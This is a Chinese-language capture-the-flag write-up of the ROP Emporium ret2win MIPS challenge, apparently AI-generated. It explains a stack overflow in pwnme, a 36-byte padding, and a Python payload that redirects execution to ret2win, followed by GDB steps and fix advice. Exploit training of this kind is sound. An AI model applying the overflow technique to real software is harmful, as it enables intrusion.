# ROP Emporium ret2win_mipsel 漏洞分析报告

## 1. 概述

| 项目 | 详情 |
|------|------|
| 目标程序 | ret2win_mipsel |
| 架构 | MIPS32 Little Endian |
| 漏洞类型 | 栈缓冲区溢出 |
| 利用技术 | ret2text |
| 严重程度 | High (CVSS 7.5) |
| CWE | CWE-121 (Stack-based Buffer Overflow) |

## 2. 漏洞详情

### 2.1 程序结构

程序包含以下关键函数：

| 函数 | 地址 | 大小 | 描述 |
|------|------|------|------|
| main | 0x00400830 | 196 bytes | 主函数 |
| pwnme | 0x004008f4 | 268 bytes | 漏洞函数 |
| ret2win | 0x00400a00 | 112 bytes | 目标函数 |

### 2.2 pwnme 函数分析

```c
// pwnme 函数伪代码
void pwnme() {
    char buffer[24];  // 位于 $sp+0x18

    // 初始化 buffer
    memset(buffer, 0, 24);

    printf("ret2win by ROP Emporium");
    printf("> ");

    // 漏洞点: read 读取 0x38 (56) 字节到 24 字节缓冲区
    read(0, buffer, 0x38);  // 溢出!
}
```

### 2.3 漏洞成因

**根本原因**: `pwnme` 函数中使用 `read` 读取用户输入，读取长度为 `0x38` (56字节)，但缓冲区只有 24 字节，导致栈溢出。

### 2.4 栈布局分析

```
栈结构 (pwnme 函数):
+------------------+
|  返回地址 (ra)   |  <- $sp+60
+------------------+
|  保存的寄存器    |
+------------------+
|   buffer[24]     |  <- $sp+0x18 (24)
+------------------+

溢出偏移量计算:
- buffer 起始位置: $sp+0x18 (24)
- 返回地址位置: $sp+60
- Padding = 60 - 24 = 36 bytes
```

## 3. 利用分析

### 3.1 利用策略

这是一个典型的 **ret2text** 漏洞利用：

1. 发送 36 字节 padding 覆盖到返回地址
2. 将返回地址覆盖为 `ret2win` 函数地址
3. `ret2win` 函数执行 `system("/bin/cat flag.txt")`
4. 程序输出 flag 内容

### 3.2 ret2win 函数

```c
// ret2win 函数伪代码
void ret2win() {
    printf("Well done! Here's your flag:");
    system("/bin/cat flag.txt");
}
```

地址: `0x00400a00`

### 3.3 利用条件

| 条件 | 状态 |
|------|------|
| Stack Canary | 未启用 |
| NX | 未启用 |
| PIE | 未启用 |
| RELRO | Partial |

由于程序未启用任何保护，利用非常简单直接。

## 4. PoC 代码

完整的利用脚本位于 `exploit.py`，核心 payload 构造：

```python
# 目标地址
RET2WIN_ADDR = 0x00400a00
PADDING = 36

def build_payload():
    payload = b'A' * PADDING
    payload += p32(RET2WIN_ADDR)
    return payload
```

Payload 结构：

```
+------------------+
|  ret2win_addr    |  <- 4 bytes (0x00400a00)
+------------------+
|   'A' * 36       |  <- padding
+------------------+
```

## 5. 运行环境要求

### 5.1 必需工具

- `qemu-mipsel-static`: MIPS 用户态模拟器
- `gdb-multiarch`: 多架构 GDB 调试器

### 5.2 安装命令

```bash
# 安装 QEMU
sudo apt-get install qemu-user-static

# 安装多架构 GDB
sudo apt-get install gdb-multiarch
```

## 6. 利用步骤

### 6.1 准备环境

```bash
# 创建 mipsel 目录并放置 libc
mkdir -p mipsel
# 复制 MIPS libc 到 mipsel 目录
```

### 6.2 执行利用

```bash
# 本地利用
python3 exploit.py --binary ./ret2win_mipsel

# 调试模式
python3 exploit.py --binary ./ret2win_mipsel --debug
# 然后连接 GDB: gdb-multiarch ./ret2win_mipsel
# target remote 127.0.0.1:1234
```

### 6.3 预期输出

```
ret2win by ROP Emporium
> [发送 payload]
Well done! Here's your flag:
ROPE{a_placeholder_32byte_flag!}
```

## 7. 调试分析

### 7.1 使用 GDB 验证

```bash
# 启动调试
qemu-mipsel-static -g 1234 -L ./mipsel ./ret2win_mipsel

# 连接 GDB
gdb-multiarch ./ret2win_mipsel
target remote 127.0.0.1:1234

# 查看 pwnme 函数
disassemble pwnme

# 查看 ret2win 函数
disassemble ret2win

# 设置断点
break *0x00400950  # read 调用后
continue
```

### 7.2 验证溢出

在 GDB 中发送 payload 后，检查返回地址是否被覆盖：

```
# 查看栈
x/20wx $sp

# 检查返回地址位置 ($sp+60)
x/wx $sp+60
# 应显示 0x00400a00 (ret2win 地址)
```

## 8. 安全影响

| 影响类型 | 等级 | 描述 |
|----------|------|------|
| 机密性 | 高 | 可读取敏感文件 (flag.txt) |
| 完整性 | 中 | 取决于目标系统配置 |
| 可用性 | 低 | 程序崩溃 |

## 9. 修复建议

1. **限制读取长度**: 确保 read 的长度不超过缓冲区大小
2. **启用栈保护**: 编译时添加 `-fstack-protector-strong`
3. **启用 PIE**: 增加地址预测难度

```c
// 安全代码示例
void pwnme_safe() {
    char buffer[24];
    memset(buffer, 0, sizeof(buffer));

    printf("ret2win by ROP Emporium");
    printf("> ");

    // 安全: 限制读取长度为缓冲区大小
    read(0, buffer, sizeof(buffer) - 1);
}
```

```bash
# 安全编译示例
mipsel-linux-gnu-gcc -fstack-protector-strong -pie ret2win.c -o ret2win_safe
```

## 10. 参考资料

- [ROP Emporium - ret2win](https://ropemporium.com/challenge/ret2win.html)
- [CWE-121: Stack-based Buffer Overflow](https://cwe.mitre.org/data/definitions/121.html)
- [MIPS Architecture Exploitation](https://github.com/mipsrop/mipsrop)

---

**报告生成时间**: 2026-05-10
**分析工具**: AI Generated Exploit Analysis